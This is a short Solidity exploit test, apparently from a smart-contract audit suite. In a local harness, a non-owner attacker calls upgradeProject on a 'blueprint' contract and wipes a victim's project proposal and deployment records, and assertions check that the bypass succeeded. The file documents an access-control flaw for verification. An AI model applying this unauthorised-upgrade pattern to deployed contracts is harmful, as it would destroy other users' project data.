// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xA11CE1);
        address attacker = address(0xB0B);
        bytes32 pid = keccak256("L05-project");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");

        (, bytes32 propBefore, bytes32[] memory depBefore) = blueprint.getProjectInfo(pid);
        assertEq(propBefore, bytes32(0), "unexpected proposal before");
        assertEq(depBefore.length, 1, "project not populated");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter, bytes32[] memory depAfter) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal not reset");
        assertEq(depAfter.length, 0, "deployment not reset");
    }
}
